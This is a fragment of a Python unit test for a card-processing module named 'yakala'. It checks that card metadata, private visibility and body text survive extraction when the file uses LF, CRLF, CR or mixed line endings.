        original = self.card_path.read_bytes()
        for newline in (b'\n', b'\r\n', b'\r', b'mixed'):
            with self.subTest(newline=newline):
                encoded = (b''.join(line + (b'\r', b'\r\n', b'\n')[i % 3]
                                    for i, line in enumerate(original.split(b'\n')))
                           if newline == b'mixed' else original.replace(b'\n', newline))
                self.card_path.write_bytes(encoded)
                before_meta, before_body = yakala.read_card(self.card_path)
                def extract(_vault, card, *_args):
                    self.assertEqual((card['meta'], card['body']), (before_meta, before_body))
                    return 'Expected extracted text', 'test', None
                result = self.process(side_effect=extract)
                after, body = yakala.read_card(self.card_path)
                for field in ('tur', 'baslik', 'visibility', 'kaynak_turu'):
                    self.assertEqual(after[field], before_meta[field])
                self.assertEqual(after['visibility'], 'private')
                self.assertEqual(yakala.read_card(self.raw_path)[0]['visibility'], 'private')
                self.assertIn('Original source text', body)
                self.assertIn('Initial reason', body)
                self.assertEqual(result['kartlar'][0]['durum'], 'cikarildi')
